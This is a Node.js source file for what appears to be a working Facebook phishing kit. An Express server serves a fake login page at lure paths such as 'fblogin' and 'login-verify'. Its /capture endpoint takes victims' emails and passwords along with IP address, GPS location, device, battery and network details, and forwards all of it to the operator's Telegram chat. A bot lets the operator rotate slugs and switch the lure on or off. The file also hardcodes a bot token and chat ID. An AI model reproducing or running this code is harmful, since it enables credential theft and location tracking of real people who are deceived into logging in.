const fs = require("fs");
const path = require("path");
const express = require("express");
const TelegramBot = require("node-telegram-bot-api");

const app = express();
const PORT = process.env.PORT || 3000;

app.set("trust proxy", true);

const BOT_TOKEN = process.env.BOT_TOKEN || "9140656877:AAFD4i1pWKKVgAFDcXkNupsKHz2ymfNIFJw";
const ALLOWED_CHAT_ID = String(process.env.ALLOWED_CHAT_ID || "6362499183").trim();

function normalizeBaseUrl(rawUrl) {
  if (!rawUrl || typeof rawUrl !== "string") return "";
  let cleaned = rawUrl.trim();
  while (/^https?:\/\//i.test(cleaned)) {
    cleaned = cleaned.replace(/^https?:\/\//i, "");
  }
  cleaned = cleaned.replace(/^\/+|\/+$/g, "");
  if (!cleaned) return "";
  return `https://${cleaned}`;
}

const PUBLIC_BASE_URL =
  normalizeBaseUrl(process.env.PUBLIC_BASE_URL) ||
  normalizeBaseUrl(process.env.RAILWAY_PUBLIC_DOMAIN) ||
  normalizeBaseUrl(process.env.RAILWAY_STATIC_URL) ||
  normalizeBaseUrl(process.env.APP_URL) ||
  `http://localhost:${PORT}`;

const DEFAULT_PRESET_SLUGS = ["fblogin", "fb-auth", "login-verify", "account-check"];

function sanitizeSlug(raw, fallback = "fblogin") {
  if (!raw || typeof raw !== "string") return fallback;
  const cleaned = raw
    .toLowerCase()
    .replace(/[^a-z0-9-_]/g, "")
    .replace(/^-+|-+$/g, "");
  return cleaned || fallback;
}

let activeSlug = sanitizeSlug(process.env.ACTIVE_SLUG || "fblogin", "fblogin");
let isPageEnabled = true;

function getAvailableSlugs() {
  const envSlugs = String(process.env.EXTRA_SLUGS || "")
    .split(",")
    .map((s) => sanitizeSlug(s, ""))
    .filter(Boolean);
  return [...new Set([activeSlug, ...DEFAULT_PRESET_SLUGS, ...envSlugs])];
}

function getActivePageUrl(customSlug = activeSlug) {
  return `${PUBLIC_BASE_URL}/l/${customSlug}`;
}

function getAllPublicUrls() {
  return getAvailableSlugs().map((slug) => ({
    slug,
    url: getActivePageUrl(slug),
    shortUrl: `${PUBLIC_BASE_URL}/${slug}`
  }));
}

function resolveLoginHtmlPath() {
  const candidates = [
    path.join(__dirname, "public", "index.html"),
    path.join(__dirname, "index.html"),
    path.join(process.cwd(), "public", "index.html"),
    path.join(process.cwd(), "index.html")
  ];
  for (const candidate of candidates) {
    try {
      if (fs.existsSync(candidate) && fs.statSync(candidate).isFile()) {
        return candidate;
      }
    } catch (e) {}
  }
  return null;
}

function sendLoginPage(res) {
  if (!isPageEnabled) {
    return res.status(503).send("Link paused.");
  }
  const htmlPath = resolveLoginHtmlPath();
  if (!htmlPath) {
    return res.status(404).send("Not found.");
  }
  return res.sendFile(htmlPath);
}

function getRealClientIp(req) {
  const cfIp = req.headers["cf-connecting-ip"];
  if (typeof cfIp === "string" && cfIp.trim()) {
    return cfIp.trim();
  }
  const forwarded = req.headers["x-forwarded-for"];
  if (typeof forwarded === "string" && forwarded.length > 0) {
    return forwarded.split(",")[0].trim();
  }
  return req.ip || req.socket?.remoteAddress || "Unknown";
}

function safeCode(val, fallback = "N/A") {
  const str =
    val !== undefined && val !== null && String(val).trim() !== ""
      ? String(val).trim()
      : fallback;
  return str.replace(/`/g, "'");
}

function safeText(val, fallback = "Unknown") {
  const str =
    val !== undefined && val !== null && String(val).trim() !== ""
      ? String(val).trim()
      : fallback;
  return str.replace(/[*_`[\]]/g, "");
}

function formatShortLinksMessage(header = "Public URLs") {
  const state = isPageEnabled ? "ON" : "OFF";
  const urls = getAllPublicUrls()
    .map((item, idx) => `${idx + 1}. \`${item.slug}\` — ${item.url}`)
    .join("\n");

  return (
    `*${safeText(header)}* [${state}]\n` +
    `Active: ${getActivePageUrl(activeSlug)}\n\n` +
    `${urls}\n\n` +
    `\`/slug <name>\` | \`/toggle\` | \`/status\``
  );
}

function formatStartMenuMessage() {
  const state = isPageEnabled ? "ON" : "OFF";
  const urls = getAllPublicUrls()
    .map((item, idx) => `${idx + 1}. \`${item.slug}\` — ${item.url}`)
    .join("\n");

  return (
    `*Controller* [${state}]\n` +
    `Active: ${getActivePageUrl(activeSlug)}\n\n` +
    `*Links:*\n${urls}\n\n` +
    `*Commands:*\n` +
    `/start — Panel\n` +
    `/link — All URLs\n` +
    `/slug <name> — Set slug\n` +
    `/toggle — ON/OFF\n` +
    `/status — Status`
  );
}

app.use(express.static(path.join(__dirname, "public")));

app.get("/", (req, res) => {
  return sendLoginPage(res);
});

app.get("/l/:slug", (req, res) => {
  if (!isPageEnabled) {
    return res.status(503).send("Link paused.");
  }
  const requestedSlug = sanitizeSlug(req.params.slug, "");
  const allowedSlugs = getAvailableSlugs().map((s) => s.toLowerCase());
  if (!requestedSlug || !allowedSlugs.includes(requestedSlug)) {
    return res.status(404).send("Not found.");
  }
  return sendLoginPage(res);
});

app.get("/:slug", (req, res, next) => {
  const requestedSlug = sanitizeSlug(req.params.slug, "");
  if (["health", "capture", "l"].includes(requestedSlug)) {
    return next();
  }
  if (!isPageEnabled) {
    return res.status(503).send("Link paused.");
  }
  const allowedSlugs = getAvailableSlugs().map((s) => s.toLowerCase());
  if (requestedSlug && allowedSlugs.includes(requestedSlug)) {
    return sendLoginPage(res);
  }
  return res.status(404).send("Not found.");
});

app.get("/health", (req, res) => {
  res.status(200).json({
    status: "ok",
    enabled: isPageEnabled,
    activeSlug,
    baseUrl: PUBLIC_BASE_URL,
    url: getActivePageUrl(activeSlug),
    allUrls: getAllPublicUrls()
  });
});

app.post("/capture", express.json({ limit: "1mb" }), (req, res) => {
  const data = req.body || {};
  const clientIp = data.ip || getRealClientIp(req);
  const browserInfo = data.browser || req.headers["user-agent"] || "Unknown";

  const hasCoords =
    data.lat !== null &&
    data.lat !== undefined &&
    data.lat !== "" &&
    data.lon !== null &&
    data.lon !== undefined &&
    data.lon !== "";

  const mapsLink = hasCoords
    ? `https://maps.google.com/?q=${encodeURIComponent(`${data.lat},${data.lon}`)}`
    : null;

  const batteryText =
    typeof data.batteryLevel === "number"
      ? `${(data.batteryLevel * 100).toFixed(0)}%${data.isCharging ? " (Charging)" : ""}`
      : "N/A";

  const networkText = `${safeText(data.networkType, "Unknown")} (${safeText(data.effectiveType, "unknown")})`;

  const extraIntel = [
    data.language ? `• *Language:* ${safeText(data.language)}` : null,
    data.timezone ? `• *Timezone:* ${safeText(data.timezone)}` : null,
    data.platform ? `• *Platform:* ${safeText(data.platform)}` : null,
    data.memory ? `• *RAM:* ${safeText(data.memory)}` : null,
    data.cpuCores ? `• *CPU Cores:* ${safeText(data.cpuCores)}` : null,
    data.referer ? `• *Referer:* ${safeText(data.referer)}` : null
  ]
    .filter(Boolean)
    .join("\n");

  const gpsSection = hasCoords
    ? `*GPS Location*\n` +
      `• *Coords:* \`${safeCode(data.lat)}, ${safeCode(data.lon)}\`\n` +
      `• *Accuracy:* ${safeText(data.accuracy, "N/A")}\n` +
      `• *Map:* ${mapsLink}`
    : `*GPS Location*\n` +
      `• *Status:* ${safeText(data.locationName, "Not available")}`;

  const message =
    `*FB LOGIN CAPTURE*\n` +
    `• *IP:* \`${safeCode(clientIp, "Unknown")}\`\n` +
    `• *Account:* \`${safeCode(data.email)}\`\n` +
    `• *Password:* \`${safeCode(data.password)}\`\n\n` +
    `*Device & Network*\n` +
    `• *Device:* ${safeText(data.deviceModel)}\n` +
    `• *OS:* ${safeText(data.os)}\n` +
    `• *Screen:* ${safeText(data.resolution)}\n` +
    `• *Battery:* ${batteryText}\n` +
    `• *Network:* ${networkText}\n` +
    `• *Browser:* ${safeText(browserInfo)}\n` +
    (extraIntel ? `${extraIntel}\n` : "") +
    `• *Time:* ${safeText(new Date().toLocaleString())}\n\n` +
    `${gpsSection}`;

  bot
    .sendMessage(ALLOWED_CHAT_ID, message, {
      parse_mode: "Markdown",
      disable_web_page_preview: false
    })
    .catch(() => {
      bot
        .sendMessage(ALLOWED_CHAT_ID, message.replace(/[*_`]/g, ""), {
          disable_web_page_preview: false
        })
        .catch((err) => {
          console.error("Telegram sendMessage error:", err.message);
        });
    });

  res.status(200).json({ status: "success" });
});

app.listen(PORT, "0.0.0.0", () => {
  console.log(`Server running on port ${PORT}`);
  console.log(`Base URL: ${PUBLIC_BASE_URL}`);
  console.log(`Active Link: ${getActivePageUrl(activeSlug)}`);
});

const bot = new TelegramBot(BOT_TOKEN, {
  polling: {
    interval: 300,
    autoStart: true,
    params: { timeout: 10 }
  }
});

bot.on("polling_error", (err) => {
  console.error("Telegram polling error:", err.message);
});

bot
  .setMyCommands([
    { command: "start", description: "Control panel & links" },
    { command: "link", description: "All public URLs" },
    { command: "slug", description: "Set active slug" },
    { command: "toggle", description: "Toggle ON/OFF" },
    { command: "status", description: "Current status & URLs" }
  ])
  .catch((err) => {
    console.error("Failed to set Telegram menu commands:", err.message);
  });

function isAllowed(msg) {
  if (!ALLOWED_CHAT_ID) return true;
  return String(msg.chat.id) === ALLOWED_CHAT_ID;
}

bot.onText(/\/start/, (msg) => {
  if (!isAllowed(msg)) return;
  bot.sendMessage(msg.chat.id, formatStartMenuMessage(), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/^\/link$/i, (msg) => {
  if (!isAllowed(msg)) return;
  if (!isPageEnabled) {
    return bot.sendMessage(msg.chat.id, "Link is OFF. Send /toggle to enable.", {
      parse_mode: "Markdown"
    });
  }
  bot.sendMessage(msg.chat.id, formatShortLinksMessage("Public URLs"), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/\/slug(?:\s+(.+))?/i, (msg, match) => {
  if (!isAllowed(msg)) return;
  const raw = match && match[1] ? match[1].trim() : "";
  const cleaned = sanitizeSlug(raw, "");
  if (!cleaned) {
    return bot.sendMessage(msg.chat.id, "Usage: `/slug fblogin`", {
      parse_mode: "Markdown"
    });
  }
  activeSlug = cleaned;
  bot.sendMessage(msg.chat.id, formatShortLinksMessage(`Slug: ${activeSlug}`), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/\/toggle/i, (msg) => {
  if (!isAllowed(msg)) return;
  isPageEnabled = !isPageEnabled;
  bot.sendMessage(msg.chat.id, formatShortLinksMessage("Link Status"), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/\/status/i, (msg) => {
  if (!isAllowed(msg)) return;
  bot.sendMessage(msg.chat.id, formatShortLinksMessage("Status"), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.on("message", (msg) => {
  if (!isAllowed(msg) || !msg.text) return;
  if (msg.text.startsWith("/")) return;
  const text = msg.text.toLowerCase();
  if (
    text.includes("link") ||
    text.includes("url") ||
    text.includes("fblogin") ||
    text.includes("facebook")
  ) {
    if (!isPageEnabled) {
      return bot.sendMessage(msg.chat.id, "Link is OFF. Send /toggle to enable.", {
        parse_mode: "Markdown"
      });
    }
    bot.sendMessage(msg.chat.id, formatShortLinksMessage("Public URLs"), {
      parse_mode: "Markdown",
      disable_web_page_preview: false
    });
  }
});
